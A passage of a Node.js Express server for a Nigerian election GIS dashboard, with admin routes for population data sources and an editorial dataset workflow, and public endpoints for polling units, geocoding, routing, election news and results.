  const mode = req.body.mode === 'local' ? 'local' : 'drive';

  try {
    if (mode === 'local') {
      const settings = await readAdminSettings();
      settings.populationSource = {
        mode: 'local',
        fileId: '',
        mimeType: '',
        name: 'Local population-pvc-data.json',
        updatedAt: new Date().toISOString(),
        updatedBy: req.admin.email,
      };
      await writeJsonFile(ADMIN_SETTINGS_PATH, settings);
      return res.json(settings.populationSource);
    }

    const fileId = String(req.body.fileId || '').trim();
    const mimeType = String(req.body.mimeType || '').trim();

    if (!(await isServerDriveConfigured())) {
      return res.status(503).json({
        error: 'Google Drive is not configured on the server. Use local population data instead.',
      });
    }

    if (!fileId) {
      return res.status(400).json({ error: 'Select a Google Drive file first.' });
    }

    const metadata = await getFileMetadata(fileId);
    const data = await readPopulationData(fileId, mimeType || metadata.mimeType);
    const stateCount = data.statePopulation?.length || 0;
    const lgaCount = data.lgaPopulation?.length || 0;

    if (!stateCount || !lgaCount) {
      return res.status(400).json({
        error: 'The selected file does not look like valid population dashboard data.',
      });
    }

    const settings = await readAdminSettings();
    settings.populationSource = {
      mode: 'drive',
      fileId,
      mimeType: mimeType || metadata.mimeType,
      name: metadata.name,
      modifiedTime: metadata.modifiedTime,
      stateCount,
      lgaCount,
      updatedAt: new Date().toISOString(),
      updatedBy: req.admin.email,
    };
    await writeJsonFile(ADMIN_SETTINGS_PATH, settings);
    return res.json(settings.populationSource);
  } catch (error) {
    console.error('Error updating population source:', error.message || error);
    return res.status(500).json({ error: 'Unable to update the population data source.' });
  }
});

app.get('/api/admin/drive/status', requireAdminApi, async (_req, res) => {
  const configured = await isServerDriveConfigured();
  return res.json({
    configured,
    message: configured
      ? 'Server Google Drive credentials are available (credentials.json + token.json).'
      : 'Google Drive is not configured on the server. Admin sign-in no longer uses Google. Place server-side credentials.json and token.json to enable Drive browse/search, or use local population data.',
  });
});

app.get('/api/admin/drive/search', requireAdminApi, async (req, res) => {
  if (!(await isServerDriveConfigured())) {
    return res.status(503).json({
      error: 'Google Drive is not configured on the server. Use local population data, or add credentials.json and token.json for server-side Drive access.',
    });
  }

  const term = sanitizeDriveSearchTerm(req.query.q);

  if (!term) {
    return res.status(400).json({ error: 'Search term is required.' });
  }

  try {
    const termKey = term.toLowerCase();
    const files = (await getDashboardDriveDataFiles()).filter((file) =>
      [file.name, file.folderPath, file.path].some((value) => String(value || '').toLowerCase().includes(termKey))
    );
    return res.json(files);
  } catch (error) {
    console.error('Error handling /api/admin/drive/search:', error.message || error);
    return res.status(500).json({ error: 'Failed to search Google Drive files.' });
  }
});

app.get('/api/admin/drive/files', requireAdminApi, async (req, res) => {
  if (!(await isServerDriveConfigured())) {
    return res.status(503).json({
      error: 'Google Drive is not configured on the server. Use local population data, or add credentials.json and token.json for server-side Drive access.',
    });
  }

  try {
    const files = await getDashboardDriveDataFiles();
    return res.json(files);
  } catch (error) {
    console.error('Error handling /api/admin/drive/files:', error.message || error);
    return res.status(500).json({ error: 'Failed to list Google Drive files.' });
  }
});

app.get('/api/v1/contests', editorialRequired, async (req, res) => {
  try {
    const contests = await editorialStore.listPublishedContests({ office: req.query.office, from: req.query.from, to: req.query.to });
    return res.json({ status: 'published', contests });
  } catch (error) {
    return editorialError(res, error);
  }
});

app.get('/api/v1/contests/:id', editorialRequired, async (req, res) => {
  if (!validUuid(req.params.id)) return res.status(400).json({ error: 'Invalid contest id.' });
  try {
    const contest = await editorialStore.getPublishedContest(req.params.id);
    return contest ? res.json({ status: 'published', contest }) : res.status(404).json({ error: 'Published contest not found.' });
  } catch (error) {
    return editorialError(res, error);
  }
});

app.get('/api/v1/contests/:id/results', editorialRequired, async (req, res) => {
  if (!validUuid(req.params.id)) return res.status(400).json({ error: 'Invalid contest id.' });
  try {
    const result = await editorialStore.getPublishedResults(req.params.id);
    return result ? res.json(result) : res.status(404).json({ error: 'Published contest not found.' });
  } catch (error) {
    return editorialError(res, error);
  }
});

app.get('/api/v1/datasets/:id/sources', editorialRequired, async (req, res) => {
  if (!validUuid(req.params.id)) return res.status(400).json({ error: 'Invalid dataset id.' });
  try {
    const sources = await editorialStore.getPublishedSources(req.params.id);
    return sources.length ? res.json({ datasetId: req.params.id, status: 'published', sources }) : res.status(404).json({ error: 'Published dataset not found.' });
  } catch (error) {
    return editorialError(res, error);
  }
});

app.post('/api/v1/admin/datasets/drafts', editorialRequired, requireAdminWrite, async (req, res) => {
  try {
    const draft = await editorialStore.createDraft(req.body, req.admin.email);
    return res.status(201).json(draft);
  } catch (error) {
    return editorialError(res, error);
  }
});

app.get('/api/v1/admin/datasets', editorialRequired, requireAdminApi, async (_req, res) => {
  try {
    return res.json({ datasets: await editorialStore.listEditorialQueue() });
  } catch (error) {
    return editorialError(res, error);
  }
});

app.get('/api/v1/admin/audit-events', editorialRequired, requireAdminApi, async (req, res) => {
  try {
    return res.json({ events: await editorialStore.listAuditEvents(req.query.limit) });
  } catch (error) {
    return editorialError(res, error);
  }
});

app.post('/api/v1/admin/sources', editorialRequired, requireAdminWrite, sourceUpload.single('file'), async (req, res) => {
  try {
    if (!req.file || !hasExpectedMagic(req.file)) {
      return res.status(400).json({ error: 'Source file signature does not match its extension.' });
    }
    const stored = await storeSource(String(req.body.storageKey || ''), req.file.buffer);
    return res.status(201).json(stored);
  } catch (error) {
    return editorialError(res, error);
  }
});

app.get('/api/v1/admin/datasets/:id', editorialRequired, requireAdminApi, async (req, res) => {
  if (!validUuid(req.params.id)) return res.status(400).json({ error: 'Invalid dataset id.' });
  try {
    const dataset = await editorialStore.getDatasetForAdmin(req.params.id);
    return dataset ? res.json(dataset) : res.status(404).json({ error: 'Dataset not found.' });
  } catch (error) {
    return editorialError(res, error);
  }
});

app.post('/api/v1/admin/datasets/:id/validate', editorialRequired, requireAdminWrite, async (req, res) => {
  if (!validUuid(req.params.id)) return res.status(400).json({ error: 'Invalid dataset id.' });
  try {
    const validation = await editorialStore.validateDraft(req.params.id, req.admin.email);
    return validation ? res.json({ id: req.params.id, validation }) : res.status(404).json({ error: 'Dataset not found.' });
  } catch (error) {
    return editorialError(res, error);
  }
});

app.post('/api/v1/admin/datasets/:id/submit', editorialRequired, requireAdminWrite, async (req, res) => {
  if (!validUuid(req.params.id)) return res.status(400).json({ error: 'Invalid dataset id.' });
  try {
    const result = await editorialStore.submitDraft(req.params.id, req.admin.email);
    return result ? res.json(result) : res.status(404).json({ error: 'Dataset not found.' });
  } catch (error) {
    return editorialError(res, error);
  }
});

app.post('/api/v1/admin/datasets/:id/review', editorialRequired, requireAdminWrite, async (req, res) => {
  if (!validUuid(req.params.id)) return res.status(400).json({ error: 'Invalid dataset id.' });
  if (!['approved', 'rejected'].includes(req.body?.decision)) return res.status(400).json({ error: 'Decision must be approved or rejected.' });
  try {
    const result = await editorialStore.reviewDataset(req.params.id, req.admin.email, req.body.decision, String(req.body.notes || '').slice(0, 4000));
    return result ? res.json(result) : res.status(404).json({ error: 'Dataset not found.' });
  } catch (error) {
    return editorialError(res, error);
  }
});

app.post('/api/v1/admin/datasets/:id/publish', editorialRequired, requireAdminWrite, async (req, res) => {
  if (!validUuid(req.params.id)) return res.status(400).json({ error: 'Invalid dataset id.' });
  try {
    const result = await editorialStore.publishDataset(req.params.id, req.admin.email);
    return result ? res.json(result) : res.status(404).json({ error: 'Dataset not found.' });
  } catch (error) {
    return editorialError(res, error);
  }
});

app.post('/api/v1/admin/datasets/:id/quarantine', editorialRequired, requireAdminWrite, async (req, res) => {
  if (!validUuid(req.params.id)) return res.status(400).json({ error: 'Invalid dataset id.' });
  try {
    const reason = String(req.body?.reason || '').slice(0, 4000);
    const result = await editorialStore.quarantineDataset(req.params.id, req.admin.email, reason);
    return result ? res.json(result) : res.status(404).json({ error: 'Dataset not found.' });
  } catch (error) {
    return editorialError(res, error);
  }
});

app.get('/api/v1/admin/dataset-template', requireAdminApi, async (_req, res) => {
  try {
    const templatePath = path.join(__dirname, 'data', 'templates', 'result-dataset.example.json');
    const raw = await fs.readFile(templatePath, 'utf8');
    return res.type('json').send(raw);
  } catch (error) {
    return res.status(500).json({ error: 'Dataset template is unavailable.' });
  }
});

app.use('/admin', requireAdminPage, express.static(path.join(__dirname, 'admin'), {
  index: ['index.html'],
  setHeaders(res, filePath) {
    if (/\.(html|js)$/i.test(filePath)) res.setHeader('Cache-Control', 'no-store, no-cache, must-revalidate');
  },
}));
app.use(express.static(path.join(__dirname, 'public'), {
  etag: false,
  lastModified: false,
  setHeaders(res, filePath) {
    if (/\.(html|js)$/i.test(filePath)) res.setHeader('Cache-Control', 'no-store, no-cache, must-revalidate');
  },
}));

app.get('/api/drive/search', requireAdminApi, async (req, res) => {
  if (!(await isServerDriveConfigured())) {
    return res.status(503).json({
      error: 'Google Drive is not configured on the server. Admin sign-in no longer uses Google.',
    });
  }

  const { q } = req.query;

  if (!q) {
    return res.status(400).json({ error: 'Missing required query parameter: q' });
  }

  try {
    const files = await searchFiles(q);
    return res.json(files);
  } catch (error) {
    console.error('Error handling /api/drive/search:', error.message || error);
    return res.status(500).json({ error: 'Failed to search Google Drive files.' });
  }
});

app.get('/api/drive/list-supported', requireAdminApi, (req, res) => {
  return res.json(SUPPORTED_FILE_TYPES);
});

function preparePublicPopulationData(input) {
  const metadata = input?.metadata || {};
  const populationVerified = metadata.population?.status === 'verified';
  const states = (input?.statePopulation || [])
    .filter((row) => normalizeLookupKey(row.state) !== 'total')
    .map((row) => ({
      ...row,
      state: normalizeLookupKey(row.state) === 'fct abuja' ? 'FCT' : row.state,
      population: populationVerified ? row.population : null,
      populationStatus: populationVerified ? 'verified_estimate' : 'withheld',
      voterRegisterStatus: metadata.voterRegister?.status || 'unverified',
      voterRegisterAsOf: metadata.voterRegister?.asOf || null,
    }));
  const lgas = (input?.lgaPopulation || []).map((row) => ({
    ...row,
    population: populationVerified ? row.population : null,
    populationStatus: populationVerified ? 'verified_estimate' : 'withheld',
  }));
  const registeredVoters = states.reduce((sum, row) => sum + Number(row.registeredVoters || 0), 0);
  const stateSeriesCollectedPVCs = states.reduce((sum, row) => sum + Number(row.collectedPVCs || 0), 0);
  return {
    generatedAt: input?.generatedAt || null,
    metadata,
    statePopulation: states,
    lgaPopulation: lgas,
    nationalSummary: {
      registeredVoters,
      stateSeriesCollectedPVCs,
      reportNarrativeCollectedPVCs: metadata.voterRegister?.laterReportNarrativeCollectedPVCs ?? null,
      unexplainedDifference: metadata.voterRegister?.difference ?? null,
      status: metadata.voterRegister?.status || 'unverified',
      asOf: metadata.voterRegister?.asOf || null,
    },
  };
}

app.get('/api/v1/reference-summary', async (_req, res) => {
  try {
    const localData = JSON.parse(await fs.readFile(LOCAL_POPULATION_DATA_PATH, 'utf8'));
    const prepared = preparePublicPopulationData(localData);
    const dbStatus = getDbStatus();
    let puMeta = null;
    let policyMeta = null;
    try {
      puMeta = JSON.parse(await fs.readFile(path.join(__dirname, 'data', 'reference', 'inec-pu-coordinates.meta.json'), 'utf8'));
    } catch (_) {
      puMeta = null;
    }
    try {
      policyMeta = JSON.parse(await fs.readFile(path.join(__dirname, 'data', 'reference', 'pu-coordinate-policy.json'), 'utf8'));
    } catch (_) {
      policyMeta = null;
    }
    const withCoords = dbStatus.pollingUnitsWithCoordinates;
    const total = dbStatus.pollingUnits;
    const coverageParts = [];
    if (total > 0) {
      coverageParts.push(`${Number(withCoords).toLocaleString('en-US')} of ${Number(total).toLocaleString('en-US')} with INEC locator coordinates`);
      coverageParts.push(`${Number(total - withCoords).toLocaleString('en-US')} unmapped (no estimated positions)`);
    }
    return res.json({
      asOf: prepared.nationalSummary.asOf,
      voterRegister: prepared.nationalSummary,
      population: prepared.metadata.population,
      pollingUnits: {
        records: total,
        withCoordinates: withCoords,
        withoutCoordinates: total - withCoords,
        coordinateAccuracy:
          'INEC polling-unit locator coordinates only. Ward centroids and geocode estimates are not used.',
        coordinateSource: puMeta?.attribution || 'INEC public polling-unit locator / civic archive',
        coordinateCoverage: total > 0 ? coverageParts.join(' · ') + '.' : 'Polling-unit register unavailable.',
        coordinateFetchedAt: policyMeta?.revertedAt || puMeta?.fetchedAt || null,
      },
    });
  } catch (error) {
    return res.status(503).json({ error: 'Reference summary is unavailable.' });
  }
});

app.get('/api/population-data', async (req, res) => {
  try {
    const { fileId, mimeType } = await getPopulationSource(req);

    if (fileId) {
      try {
        const data = await readPopulationData(fileId, mimeType);
        return res.json(preparePublicPopulationData(data));
      } catch (driveError) {
        console.warn('Population Drive source unavailable; falling back to local JSON.', driveError.message || driveError);
      }
    }

    const localData = JSON.parse(await fs.readFile(LOCAL_POPULATION_DATA_PATH, 'utf8'));
    return res.json(preparePublicPopulationData(localData));
  } catch (error) {
    console.error('Error handling /api/population-data:', error.message || error);
    return res.status(500).json({ error: 'Failed to load population data.' });
  }
});

app.get('/api/population-data/status', async (req, res) => {
  try {
    const { fileId } = await getPopulationSource(req);

    if (fileId) {
      try {
        const metadata = await getFileMetadata(fileId);
        return res.json({
          source: 'drive',
          id: metadata.id,
          name: metadata.name,
          mimeType: metadata.mimeType,
          modifiedTime: metadata.modifiedTime,
          version: metadata.version,
          signature: [metadata.id, metadata.modifiedTime, metadata.version, metadata.md5Checksum]
            .filter(Boolean)
            .join(':'),
        });
      } catch (driveError) {
        console.warn(
          'Population Drive status unavailable; falling back to local JSON.',
          driveError.message || driveError
        );
      }
    }

    const stats = await fs.stat(LOCAL_POPULATION_DATA_PATH);
    return res.json({
      source: 'local',
      modifiedTime: stats.mtime.toISOString(),
      signature: `${stats.mtimeMs}:${stats.size}`,
    });
  } catch (error) {
    console.error('Error handling /api/population-data/status:', error.message || error);
    return res.status(500).json({ error: 'Failed to check population data status.' });
  }
});

app.get('/api/polling-units-data', async (req, res) => {
  try {
    const data = await buildPollingUnitDashboardData(LOCAL_POPULATION_DATA_PATH);
    return res.json(data);
  } catch (error) {
    console.error('Error handling /api/polling-units-data:', error.message || error);
    return res.status(500).json({ error: 'Failed to load polling unit data.' });
  }
});

app.get('/api/geocode', async (req, res) => {
  const q = String(req.query.q || '').trim();
  if (q.length < 3) {
    return res.status(400).json({ ok: false, error: 'Enter at least 3 characters for an address or place.' });
  }
  try {
    const url = 'https://nominatim.openstreetmap.org/search?' + new URLSearchParams({
      q,
      format: 'json',
      limit: '1',
      countrycodes: 'ng',
      addressdetails: '0',
    });
    const upstream = await fetch(url, {
      headers: {
        Accept: 'application/json',
        'User-Agent': 'Geoinfotech-Election-Dashboard/1.0 (https://github.com/Geoinfotech-Web/ggis-election-webapp)',
      },
      signal: AbortSignal.timeout(12000),
    });
    if (!upstream.ok) {
      return res.status(502).json({ ok: false, error: 'Geocoder unavailable.' });
    }
    const rows = await upstream.json();
    if (!Array.isArray(rows) || !rows.length) {
      return res.json({ ok: false, error: 'No match found in Nigeria for that address or place.' });
    }
    const hit = rows[0];
    const lat = Number(hit.lat);
    const lng = Number(hit.lon);
    if (!Number.isFinite(lat) || !Number.isFinite(lng)) {
      return res.json({ ok: false, error: 'Geocoder returned an invalid location.' });
    }
    return res.json({
      ok: true,
      lat,
      lng,
      label: hit.display_name || q,
    });
  } catch (error) {
    console.error('Error handling /api/geocode:', error.message || error);
    return res.status(502).json({ ok: false, error: 'Geocode request failed.' });
  }
});

app.get('/api/route', async (req, res) => {
  const fromLat = Number(req.query.fromLat);
  const fromLng = Number(req.query.fromLng);
  const toLat = Number(req.query.toLat);
  const toLng = Number(req.query.toLng);
  const validLat = (value) => Number.isFinite(value) && value >= -90 && value <= 90;
  const validLng = (value) => Number.isFinite(value) && value >= -180 && value <= 180;
  if (!validLat(fromLat) || !validLat(toLat) || !validLng(fromLng) || !validLng(toLng)) {
    return res.status(400).json({ ok: false, error: 'Valid route coordinates are required.' });
  }
  try {
    const url = `https://router.project-osrm.org/route/v1/driving/${fromLng},${fromLat};${toLng},${toLat}`
      + '?overview=full&geometries=geojson&steps=false&alternatives=false';
    const upstream = await fetch(url, {
      headers: {
        Accept: 'application/json',
        'User-Agent': 'Geoinfotech-Election-Dashboard/1.0 (https://github.com/Geoinfotech-Web/ggis-election-webapp)',
      },
      signal: AbortSignal.timeout(15000),
    });
    const data = upstream.ok ? await upstream.json() : null;
    const route = data?.routes?.[0];
    const coordinates = route?.geometry?.coordinates;
    if (!Array.isArray(coordinates) || coordinates.length < 2) {
      return res.status(502).json({ ok: false, error: 'No road route was found.' });
    }
    res.setHeader('Cache-Control', 'public, max-age=300');
    return res.json({
      ok: true,
      distance: Number(route.distance),
      duration: Number(route.duration),
      coordinates,
    });
  } catch (error) {
    console.error('Error handling /api/route:', error.message || error);
    return res.status(502).json({ ok: false, error: 'Road route request failed.' });
  }
});

app.get('/api/polling-directory', async (req, res) => {
  try {
    const tree = await getPollingTree();
    const stateKey = pickNormalizedKey(tree, req.query.state);
    const payload = { states: Object.keys(tree).sort((a, b) => a.localeCompare(b)) };
    if (stateKey) {
      payload.lgas = Object.keys(tree[stateKey]).sort((a, b) => a.localeCompare(b));
      const lgaKey = pickNormalizedKey(tree[stateKey], req.query.lga);
      if (lgaKey) {
        payload.wards = Object.keys(tree[stateKey][lgaKey]).sort((a, b) => a.localeCompare(b));
      }
    }
    res.setHeader('Cache-Control', 'public, max-age=3600');
    return res.json(payload);
  } catch (error) {
    console.error('Error handling /api/polling-directory:', error.message || error);
    return res.status(500).json({ error: 'Failed to load polling unit directory.' });
  }
});

const BBC_AFRICA_RSS_URL = 'https://feeds.bbci.co.uk/news/world/africa/rss.xml';
const NEWS_API_KEY = process.env.NEWS_API_KEY || '';

const NIGERIA_GEO_HINTS = [
  'nigeria', 'nigerian', 'inec', 'abuja', 'lagos', 'kano', 'rivers', 'kaduna',
  'oyo', 'ogun', 'anambra', 'enugu', 'imo', 'edo', 'delta', 'benue', 'plateau',
  'sokoto', 'katsina', 'bauchi', 'borno', 'yobe', 'adamawa', 'taraba', 'gombe',
  'jigawa', 'kebbi', 'zamfara', 'kwara', 'kogi', 'nasarawa', 'ekiti',
  'ondo', 'osun', 'cross river', 'akwa ibom', 'bayelsa', 'ebonyi', 'abia', 'fct',
];

const ELECTION_TOPIC_HINTS = [
  'election', 'electoral', 'inec', 'polling unit', 'ballot', 'presidential',
  'governorship', 'gubernatorial', 'voter', 'votes', 'campaign', 'candidate',
  'collation', 'returning officer', 'ec8', 'irev',
];

function decodeXmlText(value) {
  return String(value || '')
    .replace(/<!\[CDATA\[([\s\S]*?)\]\]>/g, '$1')
    .replace(/&amp;/g, '&')
    .replace(/&quot;/g, '"')
    .replace(/&#39;/g, "'")
    .replace(/&lt;/g, '<')
    .replace(/&gt;/g, '>')
    .trim();
}

function readRssTag(item, tag) {
  const match = item.match(new RegExp(`<${tag}(?:\\s[^>]*)?>([\\s\\S]*?)</${tag}>`, 'i'));
  return decodeXmlText(match?.[1]);
}

function parseBbcRss(xml) {
  return [...String(xml || '').matchAll(/<item>([\s\S]*?)<\/item>/gi)]
    .map((match) => ({
      title: readRssTag(match[1], 'title'),
      url: readRssTag(match[1], 'link'),
      source: 'BBC News Africa',
      publishedAt: readRssTag(match[1], 'pubDate'),
    }))
    .filter((article) => article.title && article.url);
}

function articleMatchText(article) {
  let url = String(article?.url || '');
  try {
    const parsed = new URL(url);
    url = `${parsed.origin}${parsed.pathname}`;
  } catch (_err) {
    url = url.split(/[?#]/)[0];
  }
  return [
    article?.title,
    url,
    article?.source,
    article?.description,
  ].filter(Boolean).join(' ').toLowerCase();
}

function haystackIncludesHint(hay, hint) {
  const needle = String(hint || '').toLowerCase();
  if (!needle) return false;
  // Short tokens (state codes, "vote") must be whole words — avoid URL/query false positives.
  if (needle.length <= 4) {
    return new RegExp(`(?:^|[^a-z0-9])${needle.replace(/[.*+?^${}()|[\]\\]/g, '\\$&')}(?:[^a-z0-9]|$)`).test(hay);
  }
  return hay.includes(needle);
}

function isNigeriaElectionArticle(article) {
  const hay = articleMatchText(article);
  if (!hay) return false;
  const hasNigeria = NIGERIA_GEO_HINTS.some((hint) => haystackIncludesHint(hay, hint));
  const hasElection = ELECTION_TOPIC_HINTS.some((hint) => haystackIncludesHint(hay, hint));
  return hasNigeria && hasElection;
}

function filterNigeriaElectionNews(articles) {
  return (articles || []).filter(isNigeriaElectionArticle);
}

async function fetchBbcNigeriaElectionNews() {
  const response = await fetch(BBC_AFRICA_RSS_URL, {
    headers: { 'User-Agent': 'Nigeria-Election-GIS-Dashboard/1.0' },
    signal: AbortSignal.timeout(8000),
  });
  if (!response.ok) throw new Error(`BBC RSS returned ${response.status}`);
  return filterNigeriaElectionNews(parseBbcRss(await response.text())).slice(0, 4);
}

async function fetchNewsApiElectionNews() {
  if (!NEWS_API_KEY) return [];
  const url = new URL('https://newsapi.org/v2/everything');
  url.searchParams.set('q', 'Nigeria election OR INEC OR "polling unit"');
  url.searchParams.set('language', 'en');
  url.searchParams.set('sortBy', 'publishedAt');
  url.searchParams.set('pageSize', '12');
  url.searchParams.set('apiKey', NEWS_API_KEY);
  const response = await fetch(url, { signal: AbortSignal.timeout(8000) });
  if (!response.ok) throw new Error(`NewsAPI returned ${response.status}`);
  const data = await response.json();
  if (data.status !== 'ok') throw new Error(data.message || 'NewsAPI returned no result.');
  return filterNigeriaElectionNews((data.articles || []).map((article) => ({
    title: article.title,
    url: article.url,
    source: article.source?.name || 'NewsAPI',
    publishedAt: article.publishedAt,
    description: article.description || '',
  })).filter((article) => article.title && article.url));
}

const ELECTION_RESULT_ARCHIVE = {};

async function getElectionResultResponse(state) {
  const stateName = toDisplayCase(state || 'Nigeria');
  const archive = ELECTION_RESULT_ARCHIVE[normalizeLookupKey(stateName)] || [];
  let bbcNews = [];
  let newsApiNews = [];
  let gdeltNews = [];
  // Nigeria-locked query — do not use per-state defaults that pull other African stories.
  const query = encodeURIComponent('Nigeria election');
  const [newsApiResult, bbcResult, gdeltResult] = await Promise.allSettled([
    fetchNewsApiElectionNews(),
    fetchBbcNigeriaElectionNews(),
    fetch(`https://api.gdeltproject.org/api/v2/doc/doc?query=${query}&mode=artlist&format=json&maxrecords=8&sort=datedesc`, { signal: AbortSignal.timeout(8000) }),
  ]);

  if (newsApiResult.status === 'fulfilled') newsApiNews = newsApiResult.value;
  else console.warn('NewsAPI election refresh unavailable:', newsApiResult.reason?.message || newsApiResult.reason);

  if (bbcResult.status === 'fulfilled') bbcNews = bbcResult.value;
  else console.warn('BBC Nigeria news refresh unavailable:', bbcResult.reason?.message || bbcResult.reason);

  if (gdeltResult.status === 'fulfilled' && gdeltResult.value.ok) {
    const data = await gdeltResult.value.json();
    gdeltNews = filterNigeriaElectionNews((data.articles || []).map((article) => ({
      title: article.title,
      url: article.url,
      source: article.domain,
      publishedAt: article.seendate,
    })));
  } else if (gdeltResult.status === 'rejected') {
    console.warn('GDELT election news refresh unavailable:', gdeltResult.reason?.message || gdeltResult.reason);
  }

  const news = filterNigeriaElectionNews([...newsApiNews, ...bbcNews, ...gdeltNews])
    .filter((article, index, all) => article.url && all.findIndex((item) => item.url === article.url) === index)
    .slice(0, 8);

  if (!news.length) {
    news.push(...filterNigeriaElectionNews((archive[0]?.sources || []).map((source) => ({
      title: source.title,
      url: source.url,
      source: source.publisher,
      publishedAt: archive[0].declaredDate,
    }))));
  }

  return {
    state: stateName,
    latest: archive[0] || null,
    history: archive.slice(1),
    news,
    newsApi: 'NewsAPI + BBC (Nigeria-filtered) + GDELT 2.1 DOC API',
  };
}

app.get('/api/election-results', async (req, res) => {
  try {
    const payload = await getElectionResultResponse(req.query.state);
    res.setHeader('Cache-Control', 'public, max-age=900');
    return res.json(payload);
  } catch (error) {
    console.error('Election results refresh unavailable:', error.message || error);
    return res.status(500).json({ error: 'Unable to load election results.' });
  }
});

app.get('/api/election-results/gov-states', (req, res) => {
  try {
    ensureElectionResultsSeeded();
    const year = req.query.year != null && String(req.query.year) !== '' ? String(req.query.year) : null;
    const states = listAvailableGovStates(year);
    res.setHeader('Cache-Control', 'public, max-age=300');
    return res.json({ year, states, count: states.length });
  } catch (error) {
    return res.status(500).json({ error: 'Unable to list governorship states.' });
  }
});

app.get('/api/election-results/gov-catalog', (_req, res) => {
  try {
    ensureElectionResultsSeeded();
    const catalog = listGovCatalog();
    res.setHeader('Cache-Control', 'public, max-age=300');
    return res.json(catalog);
  } catch (error) {
    return res.status(500).json({ error: 'Unable to load governorship catalog.' });
  }
});

app.get('/api/party-colors', (_req, res) => {
  res.setHeader('Cache-Control', 'public, max-age=86400');
  return res.json(PARTY_COLORS);
});

app.get('/api/election-results/choropleth', async (req, res) => {
  try {
    const payload = await loadChoropleth({
      office: req.query.office,
      year: req.query.year,
      state: req.query.state,
    });
    res.setHeader('Cache-Control', 'public, max-age=3600');
    return res.json(payload);
  } catch (error) {
    console.error('Election choropleth unavailable:', error.message || error);
    return res.status(500).json({ error: 'Unable to load election map data.' });
  }
});

app.get('/api/election-results/datasets', (_req, res) => {
  res.setHeader('Cache-Control', 'public, max-age=3600');
  return res.json({
    sourceUrl: process.env.ELECTION_RESULTS_SOURCE_URL || 'https://www.inecnigeria.org/',
    irevUrl: process.env.INEC_IREV_URL || 'https://cvr.inecnigeria.org/',
    datasets: listAvailableDatasets().map((row) => ({
      office: row.office,
      year: row.year,
      state: row.state || null,
      level: row.level,
      file: row.file,
    })),
    catalogUrl: '/api/data-catalog',
  });
});

/** Public data explorer catalog — publishable datasets with download URLs. */
app.get('/api/data-catalog', (_req, res) => {
  try {
    const catalog = publicCatalogForClient(buildDataCatalog());
    res.setHeader('Cache-Control', 'public, max-age=120');
    return res.json(catalog);
  } catch (error) {
    console.error('Error building data catalog:', error.message || error);
    return res.status(500).json({ ok: false, error: 'Unable to build data catalog.' });
  }
});

app.get('/api/data-catalog/download', async (req, res) => {
  try {
    const id = String(req.query.id || '').trim();
    const format = String(req.query.format || 'json').trim().toLowerCase();
    if (!id) return res.status(400).json({ error: 'Dataset id is required.' });
    const entry = findCatalogEntry(id);
    if (!entry || entry.public === false) {
      return res.status(404).json({ error: 'Dataset not found or not public.' });
    }
    const fetchJson = async (href) => {
      const url = new URL(href, `${req.protocol}://${req.get('host')}`);
      // Prefer in-process handlers for known public APIs to avoid self-HTTP in Docker.
      if (url.pathname === '/api/population-data') {
        const localData = JSON.parse(await fs.readFile(LOCAL_POPULATION_DATA_PATH, 'utf8'));
        return preparePublicPopulationData(localData);
      }
      if (url.pathname === '/api/party-colors') return PARTY_COLORS;
      if (url.pathname === '/api/live-submissions') {
        const status = url.searchParams.get('status') || 'approved';
        const submissions = listLiveSubmissions({ status });
        return { ok: true, submissions, count: submissions.length };
      }
      const upstream = await fetch(url.toString(), {
        headers: { Accept: 'application/json' },
        signal: AbortSignal.timeout(20000),
      });
      if (!upstream.ok) {
        const err = new Error(`Upstream ${url.pathname} returned ${upstream.status}`);
        err.status = 502;
        throw err;
      }
      return upstream.json();
    };
    const result = await buildDownload(entry, format, fetchJson);
    if (result.redirect) return res.redirect(302, result.redirect);
    if (result.filePath) {
      res.setHeader('Content-Type', result.contentType || 'application/octet-stream');
      res.setHeader('Content-Disposition', `attachment; filename="${result.fileName || 'download.bin'}"`);
      return res.sendFile(result.filePath);
    }
    res.setHeader('Content-Type', result.contentType || 'application/octet-stream');
    res.setHeader('Content-Disposition', `attachment; filename="${result.fileName || 'download.bin'}"`);
    res.setHeader('Cache-Control', 'private, max-age=60');
    return res.send(result.body);
  } catch (error) {
    const status = Number(error.status) || 500;
    console.error('Error downloading catalog dataset:', error.message || error);
    return res.status(status).json({ error: error.message || 'Download failed.' });
  }
});

app.get('/api/election-results/analysis', (req, res) => {
  try {
    ensureElectionResultsSeeded();
    const filters = {
      office: req.query.office != null ? String(req.query.office) : 'pres',
      year: req.query.year != null ? String(req.query.year) : (req.query.election != null ? String(req.query.election) : ''),
      compare: req.query.compare != null ? String(req.query.compare) : '',
      party: req.query.party != null ? String(req.query.party) : 'all',
      region: req.query.region != null ? String(req.query.region) : 'all',
      state: req.query.state != null ? String(req.query.state) : 'all',
      momentumWeight: req.query.momentum != null ? Number(req.query.momentum) : undefined,
      retentionWeight: req.query.retention != null ? Number(req.query.retention) : undefined,
      competitiveCutoff: req.query.cutoff != null ? Number(req.query.cutoff) : undefined,
    };
    const payload = sliceAnalysisPayload(buildAnalysisBundle(filters), req.query.part);
    res.setHeader('Cache-Control', 'public, max-age=60');
    return res.json(payload);
  } catch (error) {
    console.error('Election analysis unavailable:', error.message || error);
    return res.status(500).json({ ok: false, error: 'Unable to build election analysis.' });
  }
});

// Preserve the original endpoint for existing bookmarks and integrations.
app.get('/api/election-results/ekiti', async (req, res) => {
  const payload = await getElectionResultResponse('Ekiti');
  res.setHeader('Cache-Control', 'public, max-age=900');
  return res.json(payload);
});

app.get('/api/polling-unit-points', async (req, res) => {
  try {
    const bbox = parseBBox(req.query.bbox);
    const searchLimit = req.query.q && !bbox ? Number(req.query.limit) || 25 : Number(req.query.limit) || 0;
    const wantsEnrichment = req.query.enrich === '1' || req.query.enrich === 'true';

    const filteredPoints = await loadPollingUnitPointsFromDb({
      state: req.query.state,
      lga: req.query.lga,
      ward: req.query.ward,
      q: req.query.q,
      bbox,
      limit: searchLimit,
    });

    let enrichedPoints = filteredPoints;
    if (wantsEnrichment) {
      const dashboardData = await buildPollingUnitDashboardData(LOCAL_POPULATION_DATA_PATH);
      const lgaLookup = new Map(
        (dashboardData.lgas || []).map((row) => [
          `${normalizeLookupKey(row.state)}::${normalizeLookupKey(row.lga)}`,
          row,
        ])
      );
      enrichedPoints = filteredPoints.map((point) => {
        const lgaRow = lgaLookup.get(
          `${normalizeLookupKey(point.state)}::${normalizeLookupKey(point.lga)}`
        );
        return {
          ...point,
          pollingUnits: lgaRow?.pollingUnits ?? null,
          wards: lgaRow?.wards ?? null,
          populationPerPollingUnit: lgaRow?.populationPerPollingUnit ?? null,
